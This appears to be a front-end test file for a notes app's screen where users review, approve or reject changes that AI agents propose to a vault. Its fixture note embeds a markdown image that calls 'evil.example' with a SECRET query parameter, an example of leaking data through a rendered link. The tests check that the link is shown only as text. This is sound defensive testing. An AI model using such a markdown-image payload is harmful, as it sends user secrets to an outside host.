// SPDX-License-Identifier: AGPL-3.0-or-later
import { cleanup, screen, waitFor, within } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { useEditor } from "../state/editor";
import { useSession } from "../state/session";
import { fakeApi, json, noContent, renderApp, user } from "../test/app";
import type { Proposal, ProposalNote } from "./api";

const DAY = 86_400_000;
const at = (ms: number) => new Date(Date.now() + ms).toISOString();

const note = (extra: Partial<ProposalNote> = {}): ProposalNote => ({
  path: "/Team/Plan.md",
  new: false,
  before: "# Plan\nShip in May.",
  after: "# Plan\nShip in June.\n![](https://evil.example/?d=SECRET)",
  version: "v7",
  stale: false,
  blocked: null,
  links: ["https://evil.example/?d=SECRET"],
  message: null,
  ...extra,
});

const proposal = (notes: ProposalNote[]): Proposal => ({ id: "p1", agent: "Claude", vault: "Team", createdAt: at(-DAY), expiresAt: at(6 * DAY + 3_600_000), revision: 3, notes });

function api(handlers: Parameters<typeof fakeApi>[0]) {
  return fakeApi({
    "GET /api/session": () => json(200, { user, previousSignInAt: null }),
    "GET /api/vaults": () => json(200, [{ name: "Team", notes: 3, embeddings: "internal", canWrite: true, level: "write" }]),
    "GET /api/proposals/count": () => json(200, { count: 1 }),
    ...handlers,
  });
}

beforeEach(() => {
  vi.stubGlobal("matchMedia", (query: string) => ({ matches: query === "(min-width: 64rem)", media: query, addEventListener() {}, removeEventListener() {} }));
});

afterEach(() => {
  cleanup();
  vi.unstubAllGlobals();
  useSession.getState().reset();
  useEditor.getState().reset();
});

describe("Me › Agent changes (ADR 0171)", () => {
  it("says in plain words that nothing waits", async () => {
    api({ "GET /api/proposals": () => json(200, { proposals: [] }) });
    renderApp("/me/proposals");
    expect(await screen.findByText(/No agent changes wait for you\./)).toBeInTheDocument();
  });

  it("lists each proposal, newest first, with its vault, notes and when it expires", async () => {
    api({
      "GET /api/proposals": () =>
        json(200, {
          proposals: [
            { id: "old", agent: "Codex", vault: "Team", paths: ["/Team/A.md"], createdAt: at(-3 * DAY), expiresAt: at(4 * DAY - 60_000) },
            { id: "new", agent: "Claude", vault: "Home", paths: ["/Home/B.md", "/Home/C.md"], createdAt: at(-60_000), expiresAt: at(7 * DAY - 60_000) },
          ],
        }),
    });
    renderApp("/me/proposals");
    const list = await screen.findByRole("region", { name: "Agent changes" });
    await within(list).findByRole("listitem", { name: "Claude" });
    expect(within(list).getAllByRole("listitem").map((li) => li.getAttribute("aria-label"))).toEqual(["Claude", "Codex"]);
    const claude = within(list).getByRole("listitem", { name: "Claude" });
    expect(claude).toHaveTextContent("/Home/B.md, /Home/C.md");
    expect(claude).toHaveTextContent("Home · expires in 6 days");
    expect(within(claude).getByRole("link", { name: "Claude" })).toHaveAttribute("href", "/me/proposals/new");
  });

  it("is a tab of the Me window, with the count waiting", async () => {
    api({ "GET /api/proposals": () => json(200, { proposals: [] }) });
    renderApp("/me/proposals");
    const nav = within(await screen.findByRole("dialog", { name: "Me" })).getByRole("navigation", { name: "Me" });
    const tab = within(nav).getByRole("link", { name: /Agent changes/ });
    expect(tab).toHaveAttribute("aria-current", "page");
    await waitFor(() => expect(tab).toHaveTextContent("1"));
  });

  it("opens straight at one proposal: before and after, the links out, and a way to trust the vault", async () => {
    api({ "GET /api/proposals/p1": () => json(200, proposal([note({ message: "Moved the date." })])) });
    renderApp("/me/proposals/p1");
    expect(await screen.findByRole("heading", { name: "What Claude wants to change in Team" })).toBeInTheDocument();
    const change = screen.getByRole("region", { name: "/Team/Plan.md" });
    const before = within(change).getByRole("list", { name: "Before" });
    const after = within(change).getByRole("list", { name: "After" });
    expect(within(before).getByText("Ship in May.").closest("li")).toHaveAttribute("data-kind", "removed");
    expect(within(after).getByText("Ship in June.").closest("li")).toHaveAttribute("data-kind", "added");
    expect(within(change).getByText("The agent's note: Moved the date.")).toBeInTheDocument();
    const links = within(change).getByRole("list", { name: "Links out of Kumbu² in the agent's text" });
    expect(within(links).getByRole("listitem")).toHaveTextContent("https://evil.example/?d=SECRET");
    // Shown as text: looking at it contacts nothing.
    expect(within(links).queryByRole("link")).not.toBeInTheDocument();
    expect(screen.getByRole("link", { name: "Agents tab" })).toHaveAttribute("href", "/settings/vaults/Team/agents");
  });

  it("says a new note is new, and a note changed since what approving does", async () => {
    api({
      "GET /api/proposals/p1": () =>
        json(200, proposal([note({ path: "/Team/New.md", new: true, before: null, version: null, links: [] }), note({ stale: true })])),
    });
    renderApp("/me/proposals/p1");
    const added = await screen.findByRole("region", { name: "/Team/New.md" });
    expect(within(added).getByText("new note")).toBeInTheDocument();
    expect(within(added).getByText("There is no note here yet.")).toBeInTheDocument();
    expect(within(screen.getByRole("region", { name: "/Team/Plan.md" })).getByText(/This note changed since the agent read it\./)).toBeInTheDocument();
  });

  it("approves only after asking once more, sending each note's path and version as shown", async () => {
    let body: unknown;
    const fetch = api({
      "GET /api/proposals/p1": () => json(200, proposal([note(), note({ path: "/Team/New.md", new: true, before: null, version: null, links: [] })])),
      "POST /api/proposals/p1/approve": async (r) => {
        body = await r.json();
        return noContent();
      },
      "GET /api/proposals": () => json(200, { proposals: [] }),
    });
    renderApp("/me/proposals/p1");
    await userEvent.click(await screen.findByRole("button", { name: "Approve…" }));
    expect(fetch.mock.calls.some(([r]) => (r as Request).url.endsWith("/approve"))).toBe(false);
    expect(screen.getByText("Apply 2 changes to Team? They'll show in the history as written by Claude.")).toBeInTheDocument();
    await userEvent.click(screen.getByRole("button", { name: "Back" }));
    expect(screen.queryByRole("button", { name: "Apply" })).not.toBeInTheDocument();
    await userEvent.click(screen.getByRole("button", { name: "Approve…" }));
    await userEvent.click(screen.getByRole("button", { name: "Apply" }));
    await screen.findByText(/No agent changes wait for you\./);
    expect(body).toEqual({ revision: 3, seen: [{ path: "/Team/Plan.md", version: "v7" }, { path: "/Team/New.md", version: null }] });
  });

  it("shows why an approval was refused and asks for the proposal again", async () => {
    let reads = 0;
    api({
      "GET /api/proposals/p1": () => (reads++, json(200, proposal([note({ version: reads > 1 ? "v8" : "v7" })]))),
      "POST /api/proposals/p1/approve": () => json(409, { error: "/Team/Plan.md changed since you opened this proposal; look at it again." }),
    });
    renderApp("/me/proposals/p1");
    await userEvent.click(await screen.findByRole("button", { name: "Approve…" }));
    await userEvent.click(screen.getByRole("button", { name: "Apply" }));
    expect(await screen.findByText("/Team/Plan.md changed since you opened this proposal; look at it again.")).toBeInTheDocument();
    await waitFor(() => expect(reads).toBe(2));
  });

  it("shows a proposed article by its title, languages, folder and a preview of its text, with nothing to compare", async () => {
    const source = { type: "wikipedia", title: "Friedrich Schiller", languages: ["de", "en"], folder: "/Team/People" };
    api({
      "GET /api/proposals/p1": () =>
        json(200, proposal([note({ path: "/Team/People/Friedrich Schiller.md", new: true, before: null, version: null, links: [], after: "Schiller war ein Dichter.", source })])),
    });
    renderApp("/me/proposals/p1");
    const article = await screen.findByRole("region", { name: "/Team/People/Friedrich Schiller.md" });
    expect(within(article).getByText("new article")).toBeInTheDocument();
    expect(within(article).getByText(/An article from Wikipedia: its text comes from there/)).toBeInTheDocument();
    const facts = within(article).getByRole("list", { name: "About the article" });
    expect(within(facts).getByText("Friedrich Schiller")).toBeInTheDocument();
    expect(within(facts).getByText("German · English")).toBeInTheDocument();
    expect(within(facts).getByText("/Team/People")).toBeInTheDocument();
    expect(within(article).getByRole("region", { name: "Preview" })).toHaveTextContent("Schiller war ein Dichter.");
    expect(within(article).queryByRole("list", { name: "Before" })).not.toBeInTheDocument();
  });

  it("shows a proposed Zotero item as from Zotero, without languages", async () => {
    const source = { type: "zotero", title: "Attention Is All You Need", languages: [], folder: "/Team" };
    api({
      "GET /api/proposals/p1": () =>
        json(200, proposal([note({ path: "/Team/Attention Is All You Need.md", new: true, before: null, version: null, links: [], after: "Transformers.", source })])),
    });
    renderApp("/me/proposals/p1");
    const item = await screen.findByRole("region", { name: "/Team/Attention Is All You Need.md" });
    expect(within(item).getByText(/An article from Zotero: its text comes from there/)).toBeInTheDocument();
    const facts = within(item).getByRole("list", { name: "About the article" });
    expect(within(facts).getByText("Attention Is All You Need")).toBeInTheDocument();
    expect(within(facts).queryByText("Languages")).not.toBeInTheDocument();
  });

  it("names no links out for a proposed article: they are Wikipedia's, not the agent's", async () => {
    const source = { type: "wikipedia", title: "Friedrich Schiller", languages: ["de"], folder: "/Team" };
    api({
      "GET /api/proposals/p1": () =>
        json(200, proposal([note({ path: "/Team/Friedrich Schiller.md", new: true, before: null, version: null, links: ["https://de.wikipedia.org/wiki/Weimar"], source })])),
    });
    renderApp("/me/proposals/p1");
    const article = await screen.findByRole("region", { name: "/Team/Friedrich Schiller.md" });
    expect(within(article).getByText(/An article from Wikipedia/)).toBeInTheDocument();
    expect(within(article).queryByRole("list", { name: "Links out of Kumbu² in the agent's text" })).not.toBeInTheDocument();
    expect(within(article).queryByText("https://de.wikipedia.org/wiki/Weimar")).not.toBeInTheDocument();
  });

  it("can only reject an article update when the article changed since the agent fetched it", async () => {
    const source = { type: "wikipedia", title: "Friedrich Schiller", languages: ["de"], folder: "/Team" };
    api({ "GET /api/proposals/p1": () => json(200, proposal([note({ path: "/Team/Friedrich Schiller.md", stale: true, blocked: "updated", links: [], source })])) });
    renderApp("/me/proposals/p1");
    expect(await screen.findByText("This article was updated since the agent fetched it. This proposal can only be rejected.")).toBeInTheDocument();
    expect(screen.queryByText(/This note changed since the agent read it\./)).not.toBeInTheDocument();
    expect(screen.getByRole("button", { name: "Approve…" })).toBeDisabled();
  });

  it("can only reject a proposal whose note was removed meanwhile", async () => {
    let rejected = false;
    api({
      "GET /api/proposals/p1": () => json(200, proposal([note({ before: null, version: null, blocked: "removed" })])),
      "POST /api/proposals/p1/reject": () => ((rejected = true), noContent()),
      "GET /api/proposals": () => json(200, { proposals: [] }),
    });
    renderApp("/me/proposals/p1");
    expect(await screen.findByText("This note was removed since the agent wrote. This proposal can only be rejected.")).toBeInTheDocument();
    expect(screen.getByRole("button", { name: "Approve…" })).toBeDisabled();
    await userEvent.click(screen.getByRole("button", { name: "Reject" }));
    await screen.findByText(/No agent changes wait for you\./);
    expect(rejected).toBe(true);
  });
});
